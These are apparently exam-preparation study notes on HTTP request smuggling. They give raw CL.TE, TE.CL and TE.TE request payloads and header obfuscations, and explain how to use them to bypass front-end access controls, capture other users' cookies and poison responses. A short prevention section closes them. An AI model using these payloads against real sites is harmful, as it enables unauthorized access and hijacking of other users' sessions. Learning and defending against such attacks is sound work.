# HTTP Request Smuggling: Technique Notes

> Front-end and back-end disagree on where one request ends (Content-Length vs Transfer-Encoding), so you smuggle a prefix that gets prepended to the **next** user's request. Lets you bypass front-end controls, capture requests, poison responses. Disable Burp's "Update Content-Length" auto-fix when hand-crafting; use **HTTP Request Smuggler** extension.

---

## 1. The three variants

- **CL.TE**: front-end uses `Content-Length`, back-end uses `Transfer-Encoding`.
- **TE.CL**: front-end uses `Transfer-Encoding`, back-end uses `Content-Length`.
- **TE.TE**: both support TE but one can be induced to ignore it via **obfuscation**.

## 2. Confirm (timing / differential)
HTTP Request Smuggler → "Smuggle probe". Manual CL.TE probe (back-end waits for more → timeout):
```
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```

## 3. CL.TE basic exploit
```
POST / HTTP/1.1
Host: TARGET
Content-Length: 35
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Ignore: X
```
Front-end sends it all (CL=35); back-end sees chunk `0` = end, treats the rest as a new request → `GET /admin` prepended to the next request.

## 4. TE.CL basic exploit
```
POST / HTTP/1.1
Content-Length: 4
Transfer-Encoding: chunked

5c
GET /admin HTTP/1.1
Host: TARGET
Content-Length: 15

x=1
0

```
(Chunk size `5c` hex = length of the smuggled block; back-end uses CL=4 so stops after `5c\r\n`.) Disable auto-CL update.

## 5. Obfuscating TE (TE.TE)
Make one server ignore the TE header:
```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked        (space before colon)
Transfer-Encoding:\tchunked
Transfer-Encoding: chunked\r\nTransfer-Encoding: x
```

## 6. What to do with it

- **Bypass front-end access control**: smuggle `GET /admin` (front-end blocks `/admin`, back-end trusts internal) → delete carlos.
- **Reveal front-end request rewriting**: smuggle a request that reflects the body in a response (e.g. a search that echoes) with a large CL to **capture the headers the front-end adds** (incl. the real client IP header / internal routing). 
- **Capture other users' requests**: smuggle a request whose body is a comment/store field with a big `Content-Length` → the next user's request gets appended into your stored comment → read their cookies.
- **Response queue poisoning**: smuggle a complete second request so responses desync → you receive the admin's response (incl. session).
- **HTTP/2**: H2.CL / H2.TE downgrade smuggling; CRLF injection in H2 headers (`foo: bar\r\nTransfer-Encoding: chunked`). Client-side desync / browser-powered.

## 7. Exam one-liners
```
CL.TE: CL=len, TE:chunked, "0\r\n\r\n" + smuggled GET /admin
TE.CL: TE:chunked, CL=4, chunk-size + smuggled req + "0"
obfuscate TE (space/tab/dupe)                         → TE.TE
smuggle GET /admin                                    → front-end control bypass
smuggled search w/ big CL                              → capture next user's request
H2.CL / H2.TE / header CRLF                            → HTTP/2 smuggling
```

## 8. Prevention
Use HTTP/2 end-to-end (don't downgrade); make front-end and back-end agree on length handling; reject ambiguous requests (both CL and TE); normalize before forwarding.
